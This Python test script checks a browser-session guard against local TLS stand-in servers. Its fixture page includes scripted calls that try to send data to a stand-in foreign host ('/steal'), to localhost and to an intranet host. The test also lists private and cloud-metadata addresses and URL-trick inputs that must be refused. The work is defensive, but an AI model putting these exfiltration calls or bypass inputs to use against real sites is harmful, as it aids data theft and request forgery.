"""Exercise the public-site session against local TLS servers standing in for real hosts."""
import json
import ssl
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
import g3_site_session as site  # noqa: E402

HOME = """<title>Parcel desk</title><link rel=stylesheet href="https://cdn.assets-example.net/a.css">
<script src="https://cdn.assets-example.net/a.js"></script>
<label>Parcel note <input id=n></label><label>Region <select id=r><option value=ND>North Dakota<option value=CA>California</select></label>
<label>Password <input type=password id=p></label><label>Card number <input autocomplete=cc-number id=c></label>
<button id=save onclick="fetch('https://api.parcel-example.org/save',{method:'POST',body:n.value}).then(r=>r.text()).then(t=>s.textContent=t)">Save note</button>
<output id=s aria-label=State>Idle</output><p id=probe aria-label=Probe></p>
<a href="https://other-example.com/">Leave</a><a href="/two">Second</a><a href="/slow">Slow page</a><a href="/away">Redirect out</a><a href="/asset-host">Redirect to assets</a>
<iframe src="https://other-example.com/frame"></iframe>
<script>const log=[];const add=t=>{log.push(t);probe.textContent=log.sort().join(' ')};
fetch('https://other-example.com/steal',{method:'POST',body:'x',mode:'no-cors'}).then(()=>add('LEAK-post')).catch(()=>add('post-refused'));
fetch('https://other-example.com/steal?x=1',{mode:'no-cors'}).then(()=>add('LEAK-get')).catch(()=>add('get-refused'));
fetch('http://127.0.0.1:9/').then(()=>add('LEAK-local')).catch(()=>add('local-refused'));
fetch('https://intranet.parcel-example.org/',{mode:'no-cors'}).then(()=>add('LEAK-private')).catch(()=>add('private-refused'));
try{const w=new WebSocket('wss://other-example.com/');w.onopen=()=>{};w.onmessage=()=>add('LEAK-socket')}catch(e){}
document.title=window.fromAsset?document.title:'asset missing';</script>"""
seen = []


class Site(BaseHTTPRequestHandler):
    def log_message(self, *_):
        pass

    def reply(self, status, body=b"", kind="text/html", **headers):
        self.send_response(status)
        for key, value in {"Content-Type": kind, "Content-Length": str(len(body)), "Access-Control-Allow-Origin": "*", **headers}.items():
            self.send_header(key, value)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        host = self.headers["Host"]
        seen.append(("GET", host, self.path, self.headers.get("Cookie")))
        if host == "cdn.assets-example.net":
            return self.reply(200, b"window.fromAsset=1" if self.path.endswith("js") else b"<title>assets</title>",
                              "text/javascript" if self.path.endswith("js") else "text/html" if self.path == "/" else "text/css")
        if host != "shop.parcel-example.org":
            return self.reply(200, b"<title>elsewhere</title>foreign")
        if self.path == "/":
            return self.reply(200, HOME.encode(), **{"Set-Cookie": "visit=1"})
        if self.path == "/slow":
            # The head arrives at once and the content much later, as on a slow network.
            parts = [b"<title>Slow</title>" + b" " * 2048, b"<h1>Arrived at last</h1>"]
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(sum(map(len, parts))))
            self.end_headers()
            for part in parts:
                time.sleep(0.7)
                self.wfile.write(part)
                self.wfile.flush()
            return None
        if self.path in ("/away", "/asset-host"):
            return self.reply(302, Location="https://other-example.com/" if self.path == "/away" else "https://cdn.assets-example.net/")
        self.reply(200, b"<title>Two</title><h1>Second page</h1>")

    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode()
        seen.append(("POST", self.headers["Host"], self.path, body))
        self.reply(200, f"Saved {body}".encode(), "text/plain")


def refused(call, text=""):
    try:
        call()
    except Exception as error:
        assert text in str(error), error
        return True
    raise AssertionError("was not refused")


def main():
    from playwright.sync_api import sync_playwright
    for url in ("http://shop.example/", "https://10.0.0.1/", "https://localhost/", "https://user@shop.example/", "https://shop.example:8443/",
                "https://shop.example\\@evil.example/", "https://SHOP.example/", "https://xn--/"):
        refused(lambda: site.site_host(url))
    real = site.socket.getaddrinfo
    for address in ("127.0.0.1", "10.1.2.3", "192.168.1.1", "169.254.169.254", "::1", "fd00::1", "100.64.0.1", "0.0.0.0"):
        site.socket.getaddrinfo = lambda *_a, address=address, **_k: [(0, 0, 0, "", ("93.184.216.34", 443)), (0, 0, 0, "", (address, 443))]
        refused(lambda: site.public_address("shop.example"), "not a public address")
    site.socket.getaddrinfo = real

    with tempfile.TemporaryDirectory() as folder:
        key, cert = Path(folder) / "k.pem", Path(folder) / "c.pem"
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", str(key), "-out", str(cert),
                        "-days", "2", "-subj", "/CN=fixture"], check=True, capture_output=True)
        server = ThreadingHTTPServer(("127.0.0.1", 0), Site)
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(cert, key)
        server.socket = context.wrap_socket(server.socket, server_side=True)
        threading.Thread(target=server.serve_forever, daemon=True).start()

    def resolve(host):
        if host.startswith("intranet."):
            raise PermissionError("not a public address")
        return host
    gate = site.Gate(resolve)
    gate.connect = lambda _host: site.socket.create_connection(("127.0.0.1", server.server_port), timeout=5)
    home = "https://shop.parcel-example.org"
    with sync_playwright() as pw:
        shared = site.SiteSession.launch(pw, gate, sandbox=sys.platform != "linux")
        try:
            def session():
                run = site.SiteSession(home, shared, gate, ignore_https_errors=True)
                run.max_steps = 100
                return run

            def step(run, **action):
                return run.execute(action, lambda _: True)
            with session() as run:
                step(run, type="navigate", url=home + "/", expected_title="")
                view = step(run, type="inspect_controls", terms=[])
                controls = {c["label"]: c for c in view["controls"]}
                assert view["sign_in"] is True and "Password" not in controls and "Card number" not in controls, list(controls)
                assert run.page.title() == "Parcel desk", "a passive asset must load"
                step(run, type="fill", id=controls["Parcel note"]["selector"], value="amber 9")
                step(run, type="select", id=controls["Region"]["selector"], value="CA")
                for hidden in ("p", "c"):
                    refused(lambda: step(run, type="fill", id=hidden, value="secret"))
            with session() as run:
                step(run, type="navigate", url=home + "/", expected_title="")
                controls = {c["label"]: c for c in step(run, type="inspect_controls", terms=[])["controls"]}
                step(run, type="fill", id=controls["Parcel note"]["selector"], value="amber 9")
                outcome = step(run, type="press", id=controls["Save note"]["selector"])
                assert outcome["changed"] and "Saved amber 9" in " ".join(outcome["added"]), outcome
                text = {c["label"]: c["text"] for c in step(run, type="inspect_controls", terms=[])["controls"]}
                assert text["Probe"] == "get-refused local-refused post-refused private-refused", text["Probe"]
                outcome = step(run, type="press", id=controls["Second"]["selector"])
                assert outcome["url"] == home + "/two", outcome
            with session() as run:
                step(run, type="navigate", url=home + "/", expected_title="")
                controls = {c["label"]: c for c in step(run, type="inspect_controls", terms=[])["controls"]}
                outcome = step(run, type="press", id=controls["Slow page"]["selector"])
                assert "Arrived at last" in outcome["added"], outcome
            assert not [entry for entry in seen if entry[1] == "other-example.com"], "another origin was reached"
            assert ("POST", "api.parcel-example.org", "/save", "amber 9") in seen
            for link in ("Leave", "Redirect out", "Redirect to assets"):
                with session() as run:
                    step(run, type="navigate", url=home + "/", expected_title="")
                    controls = {c["label"]: c for c in step(run, type="inspect_controls", terms=[])["controls"]}
                    refused(lambda: step(run, type="press", id=controls[link]["selector"]))
            for path in ("/away", "/asset-host"):
                with session() as run:
                    refused(lambda: step(run, type="navigate", url=home + path, expected_title=""))
            assert not [entry for entry in seen if entry[1] == "other-example.com"], "another origin was reached"
            assert all(entry[3] is None for entry in seen if entry[0] == "GET" and entry[2] == "/" and entry[1].startswith("shop")), "a session reused a cookie"
            with session() as run:
                refused(lambda: step(run, type="api_get", url=home + "/", expected="x"), "public site")
        finally:
            shared.close()
            gate.close()
            server.shutdown()
    print(json.dumps({"event": "site_session_checked", "requests": len(seen), "gate_refusals": gate.refused}))


if __name__ == "__main__":
    main()
